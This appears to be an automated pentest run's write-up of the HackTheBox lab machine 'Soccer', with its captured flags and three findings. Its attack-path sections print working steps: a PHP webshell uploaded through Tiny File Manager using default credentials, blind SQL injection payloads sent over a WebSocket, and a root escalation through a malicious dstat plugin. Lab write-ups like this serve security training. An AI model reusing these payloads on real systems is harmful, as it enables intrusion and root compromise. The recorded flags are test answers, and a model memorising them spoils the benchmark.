# Soccer (HTB machine 519)

- **Difficulty** 43 (Easy), Linux
- **Started** 2026-11-27T10:20:54Z, IP `10.129.138.97`
- **ArTeX task** 123
- **User flag** `3e8a91e1ee2136aa0588090b25da4c56` — accepted
- **Root flag** `efeb27de29693ad270d4f2df7d06d1eb` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 98 blobs referencing `10.129.138.97`.
- ArTeX task `123`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Tiny File Manager 2.4.3 default admin credentials + world-writable uploads leading to PHP RCE (finding #246, `default_credentials`)
  - **high** — Boolean-based blind SQL injection in WebSocket 'id' parameter (soc-player.soccer.htb:9091) (finding #247, `sqli`)
  - **high** — doas permits player to run dstat as root with a player-writable plugin directory (root via plugin import) (finding #248, `privilege_escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: soccer.htb → 10.129.138.97 (Ubuntu 20.04.5 LTS, kernel 5.4.0-135-generic), nginx/1.18.0. (finding #246)
- Interface: POST /tiny/tinyfilemanager.php (params fm_usr, fm_pwd), POST /tiny/tinyfilemanager.php?p=<dir>&upload (multipart fields p, fullpath, file), and every file served under /tiny/. (finding #246)
- Component/version: H3K Tiny File Manager V2.4.3 (define('VERSION', '2.4.3') in /var/www/html/tiny/tinyfilemanager.php), $use_auth = true. (finding #246)
- Misconfiguration: /var/www/html/tiny/uploads = drwxr-xrwx root:root (0757). (finding #246)
- Also present in config but not exercised for authentication: second account user with hash commented //12345 (read-only user). (finding #246)
- Asset: 10.129.138.97 (HTB "Soccer", Linux), vhost soc-player.soccer.htb, reached through the nginx reverse proxy on port 80. (finding #247)
- Interface: ws://soc-player.soccer.htb:9091 (Express/Node WebSocket, plain ws://, no auth), JSON message {"id": <string>} — the same message the /check page JS sends. (finding #247)
- Vulnerable data: MySQL soccer_db, table accounts (columns id, username, password, email), plaintext passwords. (finding #247)
- Front-end entry point: /check (behind the /login session, but the WebSocket service itself does not require it). (finding #247)
- Version specifics: X-Powered-By: Express on port 80; the WS listener is a separate Node process on 9091. Exact application version not printed by the server (unverified). (finding #247)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #246 (critical, `default_credentials`) — Tiny File Manager 2.4.3 default admin credentials + world-writable uploads leading to PHP RCE**
- **Attack path:** Tiny File Manager 2.4.3 is exposed at http://soccer.htb/tiny/tinyfilemanager.php on 10.129.138.97 (nginx 1.18.0, Ubuntu 20.04.5) and accepts the shipped default credentials admin:<redacted> Because /var/www/html/tiny/uploads is world-writable (0757) and PHP is executed from there, an authenticated attacker can upload a PHP webshell and run arbitrary commands as www-data.
- **Reproduction / commands:** (1) Confirm Tiny File Manager and its login form: curl -s --noproxy '*' -H 'Host: soccer.htb' \ http://10.129.138.97/tiny/tinyfilemanager.php | grep -E 'fm_usr | fm_pwd | Tiny File Manager' (2) Authenticate with default credentials and store the session cookie: <redacted> -s --noproxy '*' -i -c cj.txt -H 'Host: soccer.htb' \ http://10.129.138.97/tiny/tinyfilemanager.php # expect: HTTP/1.1 302 Found, Set-Cookie: <redacted> Location … (3) Verify the target directory is world-writable when browsing p=tiny: ['', 'uploads', 'Folder', '19.11.22 04:55', '0757', 'root:root', ''] (4) Create and upload the webshell: printf '%s' '<?php if(isset($_GET["c"])){ system($_GET["c"]); } ?>' > shell.php curl -s --noproxy '*' -b cj.txt -H 'Host: soccer.htb' \ 'http://10.129.138.97/tiny/tinyfilemanager.php?p=tiny/uploads&upload' # expect …

**Finding #247 (high, `sqli`) — Boolean-based blind SQL injection in WebSocket 'id' parameter (soc-player.soccer.htb:9091)**
- **Attack path:** The ticket-check WebSocket service behind soc-player.soccer.htb (ws://10.129.138.97:9091) takes the JSON field id from the client and concatenates it directly, unquoted, into the numeric predicate of a SQL query, answering only Ticket Exists / Ticket Doesn't Exist. This is a boolean-based blind SQL injection that lets an unauthenticated remote client read arbitrary data from the MySQL database soccer_db; it was used to extract the plaintext password of the application user player, which then authenticated over SSH and yielded user.txt.
- **Reproduction / commands:** (1) Resolve the vhosts (the container's /etc/hosts is writable in this environment; otherwise use -H 'Host: ...' on every HTTP request): echo "10.129.138.97 soccer.htb soc-player.soccer.htb" >> /etc/hosts (2) Confirm the services: nmap -p22,80,9091 -sV 10.129.138.97 → nginx on 80, SSH on 22, Express/Node on 9091. (3) Reach the front end and create a session so /check is served (needed only to obtain the page/JS; the WS port is directly reachable): curl -s -c cj -H 'Host: soc-player.soccer.htb' --data-urlencode 'email=test@test.com' --data-urlencode 'username=tester1' … (4) Open an unauthenticated WebSocket to ws://10.129.138.97:9091 with header Host: soc-player.soccer.htb:9091 and send {"id":"1 OR 1=1"} → Ticket Exists; send {"id":"0 OR 1=2"} → Ticket Doesn't Exist.

**Finding #248 (high, `privilege_escalation`) — doas permits player to run dstat as root with a player-writable plugin directory (root via plugin import)**
- **Attack path:** On the HTB host 10.129.138.97 (soccer.htb, Linux/Ubuntu), the doas configuration at /usr/local/etc/doas.conf grants the unprivileged account player passwordless execution of /usr/bin/dstat as root, while dstat's plugin directory /usr/local/share/dstat is owned root:<redacted> with mode 0770 and dstat 0.8.0 imports every selected plugin with imp.load_module. A member of group player can therefore drop a dstat_<name>.py file whose module-level code is executed by the root dstat process — a direct, trivially reproducible local privilege escalation from player to root.
- **Reproduction / commands:** (1) Confirm the delegated command and that it is passwordless to root: # permit nopass player as root cmd /usr/bin/dstat (2) Confirm the plugin directory is writable by group player: # drwxrwx--- 2 root player 4096 Dec 12 2022 . ls -la /usr/share/dstat | head -3 # drwxr-xr-x 3 root root ... dstat.py <- not writable, only one usable path (3) Drop a plugin whose module-level code runs as root: cat > /usr/local/share/dstat/dstat_priv.py <<'PY' os.system("cat /root/root.txt > /tmp/rootflag.txt 2>/tmp/rootflag.err; chmod 644 /tmp/rootflag.txt") (4) Ask dstat to load that plugin through the doas rule (run from a directory you can write, e.g. /tmp): cd /tmp && doas /usr/bin/dstat --priv 1 1 >/dev/null 2>&1; echo "exit=$?"

### Privilege escalation

- **Finding #246 (critical) — Tiny File Manager 2.4.3 default admin credentials + world-writable uploads leading to PHP RCE:** Tiny File Manager 2.4.3 is exposed at http://soccer.htb/tiny/tinyfilemanager.php on 10.129.138.97 (nginx 1.18.0, Ubuntu 20.04.5) and accepts the shipped default credentials admin:<redacted> Because /var/www/html/tiny/uploads is world-writable (0757) and PHP is executed from there, an authenticated attacker can upload a PHP webshell and run arbitrary commands as www-data.
- **Finding #248 (high) — doas permits player to run dstat as root with a player-writable plugin directory (root via plugin import):** On the HTB host 10.129.138.97 (soccer.htb, Linux/Ubuntu), the doas configuration at /usr/local/etc/doas.conf grants the unprivileged account player passwordless execution of /usr/bin/dstat as root, while dstat's plugin directory /usr/local/share/dstat is owned root:<redacted> with mode 0770 and dstat 0.8.0 imports every selected plugin with imp.load_module. A member of group player can therefore drop a dstat_<name>.py file whose module-level code is executed by the root …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 519).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=123` has status `done`, completed `2026-11-27T10:28:32.252291+00:00`.
- Findings recorded for this task: 3 (finding IDs #246, #247, #248).
- Measured impact recorded in finding reports: #246: Credential guessing: 1 of 4 tested default pairs authenticated (admin:<redacted>; admin:admin, admin:<redacted>, admin:<redacted> all failed). Success was distinguished by the post-login redirect Location: .../tinyfilemanager.php?p= plus Sign Out in the authenticated page body. … | #247: Boolean oracle proven with logically opposite predicates: 0 OR 1=1 → Ticket Exists, 0 OR 1=2 → Ticket Doesn't Exist (2/2, live execution). Database-fingerprint predicate 0 OR (DATABASE()='soccer_db') → Exists vs 0 OR (DATABASE()='x') → Doesn't Exist: 2/2 correct. Schema …

### Source references

- Queue entry: `notes/queue.json` (id 519, slug `soccer-519`, state `solved`, retired `true`).
- Task record: `data/tasks/123/` (26 files; task name `HTB Soccer (10.129.138.97)`).
- Local ARTEX task DB findings: #246, #247, #248.
- Captured transcripts: `data/transcripts/conv-247.jsonl`, `data/transcripts/conv-248.jsonl`, `data/transcripts/conv-249.jsonl`, `data/transcripts/exp123-planner.jsonl`, `data/transcripts/exp123-worker-i1587.jsonl`, `data/transcripts/exp123-worker-i1594.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 98 blobs referencing `10.129.138.97`.
- Historical ARTEX run log: `.work/logs/box-519.log` (main checkout).
